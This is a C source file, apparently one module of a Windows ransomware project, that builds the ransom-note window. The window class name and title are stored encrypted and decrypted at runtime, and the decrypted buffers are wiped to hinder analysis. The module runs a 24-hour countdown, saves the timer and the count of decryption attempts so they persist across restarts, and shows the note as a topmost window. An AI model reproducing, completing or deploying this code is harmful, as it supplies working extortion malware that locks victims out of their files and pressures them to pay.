/* Author: Jahanzaib Ashraf Mir
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

No part of this script may be reproduced,published,
distributed, modified,or executed on any unauthorized systems,
networks, or servers, by any means or in any form,
without the prior written permission of the copyright owner.
Unauthorized use, deployment, or duplication is strictly prohibited and may result in legal action.*/

#include "gui_main.h"
#include "gui_resources.h"
#include "gui_window.h"
#include "gui_utils.h"
#include "gui_state.h"
#include "../ncrypt/strenc.h"

static const BYTE gm_wcname[] = { 0xEA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0x90, 0x39, 0xC9, 0x48, 0xAD, 0x35, 0xE9, 0x54, 0xB6, 0x3D };
static const BYTE gm_title[] = { 0xEA, 0x72, 0x91, 0x1D, 0xF5, 0x62 };

static void SDecW(wchar_t *wout, int wmax, const BYTE *enc, size_t encLen) {
    char nbuf[256];
    SeDec(nbuf, enc, encLen);
    MultiByteToWideChar(CP_UTF8, 0, nbuf, -1, wout, wmax);
    SecureZeroMemory(nbuf, sizeof(nbuf));
}

 /* ShowRansomNoteWindow */
void ShowRansomNoteWindow(void) {
    HMODULE hInst = GetModuleHandle(NULL);

    INITCOMMONCONTROLSEX icc = { sizeof(icc), ICC_WIN95_CLASSES };
    InitCommonControlsEx(&icc);

    CreateResources();

    wchar_t wcName[20], winTitle[8];
    SDecW(wcName, 20, gm_wcname, sizeof(gm_wcname));
    SDecW(winTitle, 8, gm_title, sizeof(gm_title));

    WNDCLASSEXW wc;
    ZeroMemory(&wc, sizeof(wc));
    wc.cbSize        = sizeof(wc);
    wc.lpfnWndProc   = RansomWndProc;
    wc.hInstance     = hInst;
    wc.hCursor       = LoadCursor(NULL, IDC_ARROW);
    wc.hbrBackground = g_hbrRightPanel;
    wc.lpszClassName = wcName;
    wc.hIcon         = LoadIcon(NULL, IDI_WARNING);
    wc.hIconSm       = LoadIcon(NULL, IDI_WARNING);
    RegisterClassExW(&wc);

    ULONGLONG savedTimer = 0;
    int savedAttempts = 0;
    DWORD savedEncDone = 0;

    if (StateLoad(&savedTimer, &savedAttempts, &savedEncDone) && savedEncDone) {
        FILETIME ft;
        GetSystemTimeAsFileTime(&ft);
        ULONGLONG now = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
        ULONGLONG max24h = (ULONGLONG)24 * 60 * 60 * 10000000ULL;

        if (savedTimer > now && (savedTimer - now) <= max24h) {
            g_timerEndFileTime = savedTimer;
        } else if (savedTimer <= now) {
            g_timerEndFileTime = now;
        } else {
            g_timerEndFileTime = now + max24h;
        }
        g_decryptAttempts = savedAttempts;
    } else {
        FILETIME ft;
        GetSystemTimeAsFileTime(&ft);
        ULONGLONG now = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
        g_timerEndFileTime = now + (ULONGLONG)24 * 60 * 60 * 10000000ULL;
        g_decryptAttempts = 0;
        StateSave(g_timerEndFileTime, g_decryptAttempts, 1);
    }

    int winW = 1060, winH = 680;
    int scrW = GetSystemMetrics(SM_CXSCREEN);
    int scrH = GetSystemMetrics(SM_CYSCREEN);
    int posX = (scrW - winW) / 2;
    int posY = (scrH - winH) / 2;

    HWND hWnd = CreateWindowExW(
        WS_EX_TOPMOST,
        wcName, winTitle,
        WS_CAPTION | WS_SYSMENU | WS_MINIMIZEBOX | WS_MAXIMIZEBOX | WS_THICKFRAME,
        posX, posY, winW, winH,
        NULL, NULL, hInst, NULL
    );

    SecureZeroMemory(wcName, sizeof(wcName));
    SecureZeroMemory(winTitle, sizeof(winTitle));

    if (!hWnd) { DestroyResources(); return; }

    ShowWindow(hWnd, SW_SHOW);
    UpdateWindow(hWnd);
    UpdateAttemptsDisplay(hWnd);
    UpdateTimerDisplay(hWnd);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    DestroyResources();
}
